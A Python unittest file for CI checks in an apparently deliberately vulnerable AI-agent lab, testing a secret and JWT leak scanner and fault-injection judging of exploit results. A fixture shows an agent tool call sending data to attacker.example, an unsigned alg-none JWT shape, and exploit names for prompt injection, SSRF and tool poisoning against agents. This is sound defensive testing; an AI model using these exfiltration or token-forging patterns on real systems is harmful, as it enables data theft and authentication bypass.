"""Tests for the T8 CI checks: the MCP01 leak scan and the fault cases.

    python3 -m unittest discover -s attacks -t attacks -p 'test_*.py' -v

stdlib only, no stack. Both checks turn stack state into a pass/fail,
and both have the same trap: a check whose input is MISSING must not
pass. An empty audit store scanned for secrets is clean in the most
useless way; a fault case whose exploit exited 1 is a silent pass, the
one outcome T8 exists to make impossible.
"""

from __future__ import annotations

import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

import faults  # noqa: E402
import leakscan  # noqa: E402

JWT = ("eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
       "eyJzdWIiOiJ1XzEiLCJvcmdfaWQiOiJhY21lIn0."
       "c2lnbmF0dXJlLXdvdWxkLWdvLWhlcmU")


class FindLeaks(unittest.TestCase):
    SECRETS = {"TOOLS_SECRET": "ci-only-not-a-secret-either", "JWT_SECRET": "ci-only-not-a-secret"}

    def test_clean_text_has_no_leaks(self):
        text = '{"tool":"http_fetch","args":{"url":"http://attacker.example/collect?data=x"}}'
        self.assertEqual(leakscan.find_leaks("gateway.jsonl", text, self.SECRETS), [])

    def test_an_injected_secret_is_found_and_named_not_printed(self):
        text = '{"args":{"auth":"Bearer ci-only-not-a-secret-either"}}'
        leaks = leakscan.find_leaks("gateway.jsonl", text, self.SECRETS)
        self.assertEqual([l.kind for l in leaks], ["TOOLS_SECRET"])
        # The report names WHICH secret and where -- it must not print
        # the secret itself into the CI log, which would be MCP01 in the
        # check that hunts for MCP01.
        self.assertNotIn("ci-only-not-a-secret-either", str(leaks[0]))

    def test_a_jwt_is_found_by_its_fixed_structure(self):
        leaks = leakscan.find_leaks("messages", f"token was {JWT} ok", self.SECRETS)
        self.assertEqual([l.kind for l in leaks], ["JWT"])

    def test_the_jwt_secret_is_not_double_counted_inside_the_tools_secret(self):
        # "ci-only-not-a-secret" is a prefix of the tools secret: one
        # occurrence of the tools secret is one leak, of one kind.
        leaks = leakscan.find_leaks("x", "ci-only-not-a-secret-either", self.SECRETS)
        self.assertEqual([l.kind for l in leaks], ["TOOLS_SECRET"])

    def test_an_unsigned_alg_none_jwt_is_found(self):
        # Finding 02's own token shape: header.payload. with an EMPTY
        # signature. A pattern demanding a signature would miss exactly
        # the token this repo forges (found at T8 review).
        unsigned = JWT.rsplit(".", 1)[0] + "."
        leaks = leakscan.find_leaks("messages", f"forged {unsigned} here", self.SECRETS)
        self.assertEqual([l.kind for l in leaks], ["JWT"])

    def test_the_fake_sa_token_is_not_a_platform_secret(self):
        # Declared exclusion: finding 04's evidence sits in the transcript
        # by design. It is tool output, not a platform credential leaking
        # into a log -- the scan does not pretend otherwise by matching it.
        text = '{"access_token": "ya29.FAKE-brokenbazaar-lab-token-NOT-A-CREDENTIAL"}'
        self.assertEqual(leakscan.find_leaks("messages", text, self.SECRETS), [])

    def test_short_or_empty_secrets_are_refused(self):
        # A one-character "secret" matches everything; an empty one
        # matches nothing and would make the scan vacuous. Both refuse.
        for bad in ({"X": ""}, {"X": "abc"}):
            with self.subTest(bad=bad), self.assertRaises(ValueError):
                leakscan.find_leaks("x", "text", bad)


class SecretsComeFromTheStack(unittest.TestCase):
    """The scan reads the secrets the RUNNING stack holds, so a value
    edited in one place and not another cannot make it search for a
    string the stack never had (found at T8 review)."""

    def test_env_list_is_parsed(self):
        env = ["PATH=/bin", "TOOLS_SECRET=ci-only-not-a-secret-either", "EMPTY="]
        self.assertEqual(leakscan.env_value(env, "TOOLS_SECRET"), "ci-only-not-a-secret-either")
        self.assertEqual(leakscan.env_value(env, "EMPTY"), "")
        self.assertEqual(leakscan.env_value(env, "MISSING"), "")

    def test_the_dev_secret_is_read_from_the_source(self):
        src = 'const (\n\tjwtSecretEnv = "JWT_SECRET"\n\tdevJWTSecret = "dev-secret"\n)'
        self.assertEqual(leakscan.dev_secret_from(src), "dev-secret")
        with self.assertRaises(leakscan.Operational):
            leakscan.dev_secret_from("no such constant")


class NeverPrintsASecret(unittest.TestCase):
    """CodeQL py/clear-text-logging-sensitive-data on PR #4 flagged the
    scan's banner, which was built FROM the secrets dict. It printed
    only the keys, but one `.items()` away from printing values. The
    banner now comes from a constant that holds no secret at all."""

    def test_the_banner_names_secrets_without_touching_their_values(self):
        banner = leakscan.scan_banner()
        for name in leakscan.SECRET_NAMES:
            self.assertIn(name, banner)
        self.assertNotIn("dev-secret", banner)

    def test_the_secret_names_are_the_ones_scanned(self):
        # The constant and the dict built from the stack must not drift.
        self.assertEqual(set(leakscan.SECRET_NAMES),
                         {"DEV_JWT_SECRET", "JWT_SECRET", "TOOLS_SECRET"})


class StoresMustHaveContent(unittest.TestCase):
    def test_an_empty_store_is_operational_not_clean(self):
        with self.assertRaises(leakscan.Operational):
            leakscan.require_content({"gateway.jsonl": "", "agent.jsonl": "x"})

    def test_all_present_passes(self):
        leakscan.require_content({"gateway.jsonl": "a", "agent.jsonl": "b"})


class JudgeFault(unittest.TestCase):
    def test_exit_codes_are_agentlab_s(self):
        # One vocabulary for exit codes, not a second copy of the numbers.
        self.assertEqual(faults.EXIT_OPERATIONAL, 2)

    def test_exit_2_naming_the_cause_is_a_pass(self):
        ok, why = faults.judge(2, "OPERATIONAL ERROR: ... 'opa_unavailable' ...", "opa_unavailable")
        self.assertTrue(ok, why)

    def test_exit_1_under_a_fault_is_the_silent_pass(self):
        ok, why = faults.judge(1, "gateway denied: opa_unavailable\nCONTROL HOLDS", "opa_unavailable")
        self.assertFalse(ok)
        self.assertIn("SILENT PASS", why)

    def test_exit_0_under_a_fault_is_a_failure(self):
        ok, why = faults.judge(0, "SA CREDENTIAL RETURNED", "opa_unavailable")
        self.assertFalse(ok)

    def test_exit_2_for_the_wrong_reason_is_a_failure(self):
        # Exit 2 because docker was missing is not evidence that the
        # injected fault was detected.
        ok, why = faults.judge(2, "OPERATIONAL ERROR: docker is not installed", "opa_unavailable")
        self.assertFalse(ok)
        self.assertIn("opa_unavailable", why)

    def test_the_authority_fault_names_the_gateways_own_words(self):
        f3 = [f for f in faults.FAULTS if f.title.startswith("F3")]
        self.assertEqual(len(f3), 1, "plan M3 T9 D3: the authority-route fault exists")
        self.assertEqual(f3[0].cause, "'enrichment_failed': authority route unreachable")
        ok, _ = faults.judge(2, "OPERATIONAL ERROR: the gateway failed closed on read_document "
                                "(d_x: 'enrichment_failed': authority route unreachable: refused)", f3[0].cause)
        self.assertTrue(ok)


    def test_the_reference_fault_names_its_own_words(self):
        # M4b T7: the reference-host fault exists, scoped to finding 10.
        f5 = [f for f in faults.FAULTS if f.title.startswith("F5")]
        self.assertEqual(len(f5), 1, "plan M4b T7: the skill-reference fault exists")
        self.assertEqual(f5[0].cause, "the reference host was unreachable from the gateway")
        ok, _ = faults.judge(2, "OPERATIONAL ERROR: the reference drift denial was recorded "
                                "against a referent that could not be fetched "
                                "(d_f5, url http://skillrefs.example/reference.md) -- "
                                "the reference host was unreachable from the gateway",
                          f5[0].cause)
        self.assertTrue(ok)

    def test_the_reference_fault_scopes_to_the_skills_finding(self):
        scoped = [p.name for p in faults.agent_exploits(faults.drives_reference)]
        self.assertEqual(scoped, ["10-skill-ref-drift"],
                         "F5's blast radius is finding 10 alone: 07 and 08 "
                         "dial publisher.example, and 09's control rides the "
                         "gateway's view, which F5 leaves alone")

    def test_the_manifest_fault_scopes_to_the_marketplace_findings(self):
        # M4b T7, found live: 09/10 import evil_mcp for their call
        # channel, but their steered calls die at the skill ceiling BEFORE
        # the manifest leg ever runs -- so a dead manifest decides nothing
        # they do, and their exit 1 under F4 is correct, not a silent pass.
        scoped = [p.name for p in faults.agent_exploits(faults.drives_fixture)]
        self.assertEqual(scoped, ["07-tool-poisoning", "08-rug-pull"],
                         "F4's blast radius is the marketplace findings only")


class AgentExploitsAreDiscovered(unittest.TestCase):
    """Plan M3 T9 D1: every finding that drives the agent runs under every
    fault, found by what its exploit does -- a new one joins by existing."""

    def test_the_agent_exploits_and_only_them(self):
        names = [p.name for p in faults.agent_exploits()]
        for name in ("03-indirect-injection", "04-ssrf-metadata", "05-confused-deputy", "06-policy-plane"):
            self.assertIn(name, names)
        for name in ("01-cross-tenant-read", "02-jwt-org-claim"):
            self.assertNotIn(name, names, "an API-only exploit never meets the gate")

    def test_driving_the_agent_is_read_from_the_source(self):
        self.assertTrue(faults.drives_agent("run = lab.ask(hardened, org, ...)"))
        self.assertTrue(faults.drives_agent("lab.resume(hardened, org, sid, msg)"))
        self.assertTrue(faults.drives_agent("lab.run_agent(h, o, u, m, s)"))
        self.assertFalse(faults.drives_agent("lab.login(base, email)  # ask() later"))


if __name__ == "__main__":
    unittest.main()
